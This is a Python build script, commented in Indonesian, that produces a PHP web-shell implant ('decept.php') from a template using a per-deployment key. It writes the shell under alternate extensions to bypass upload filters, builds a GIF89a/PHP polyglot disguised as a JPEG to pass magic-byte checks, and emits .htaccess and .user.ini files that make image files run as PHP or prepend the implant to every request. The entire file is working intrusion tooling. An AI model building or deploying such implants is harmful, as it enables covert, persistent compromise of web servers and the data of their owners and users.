#!/usr/bin/env python3
"""Build the PHP implant from the template with a fresh per-deployment key.

    python build.py                # kunci baru (acak), tulis decept.php + varian
    python build.py --key <hex64>   # pakai ulang kunci yang sudah ada

Output di direktori ini:
    decept.php          shell utama
    decept.phtml/sphp5/pht/phar   varian nama file (upload bypass)
    decept.jpg          polyglot GIF89a (untuk upload yang cek magic bytes)
    decept.key          kunci hex, mode 0600 -- jangan ikut ter-upload
    .htaccess           handler PHP untuk ekstensi gambar
    .user.ini           auto_prepend_file (kalau .htaccess dilarang)
"""
from __future__ import annotations

import argparse
import secrets
from pathlib import Path

HERE = Path(__file__).resolve().parent
GIF_PREFIX = b"GIF89a\x01\x00\x01\x00\x00\x00\x00;\n"  # valid getimagesize header
VARIANTS = ["phtml", "php5", "pht", "phar"]


def build(key_hex: str | None = None) -> dict:
    key = key_hex or secrets.token_hex(32)
    if len(key) != 64:
        raise ValueError("kunci harus 64 karakter hex (32 byte)")
    tpl = (HERE / "decept.php.tpl").read_text()
    code = tpl
    for i in range(4):
        code = code.replace(f"%K{i + 1}%", key[i * 16:(i + 1) * 16])
    assert "%K" not in code

    written = []
    (HERE / "decept.php").write_text(code)
    written.append("decept.php")
    for ext in VARIANTS:
        (HERE / f"decept.{ext}").write_text(code)
        written.append(f"decept.{ext}")

    # polyglot: header GIF valid, kode PHP setelah trailer
    (HERE / "decept.jpg").write_bytes(GIF_PREFIX + code.encode())
    written.append("decept.jpg")

    key_file = HERE / "decept.key"
    key_file.write_text(key + "\n")
    key_file.chmod(0o600)
    written.append("decept.key")

    (HERE / ".htaccess").write_text(
        "# eksekusi PHP untuk file berekstensi gambar (butuh AllowOverride FileInfo/Options)\n"
        "AddHandler application/x-httpd-php .jpg .jpeg .png .gif .phtml .php5 .pht .phar\n"
        "AddType application/x-httpd-php .jpg .jpeg .png .gif\n"
    )
    (HERE / ".user.ini").write_text(
        "; dipakai kalau .htaccess dilarang (PHP-FPM membaca ini tiap 5 menit)\n"
        "auto_prepend_file=decept.jpg\n"
    )
    written += [".htaccess", ".user.ini"]
    return {"key": key, "files": written}


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", default=None)
    args = ap.parse_args()
    out = build(args.key)
    print(f"kunci: {out['key']}")
    print("file :", ", ".join(out["files"]))
    print("klien: python client.py -u https://host/decept.php -k decept.key probe")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
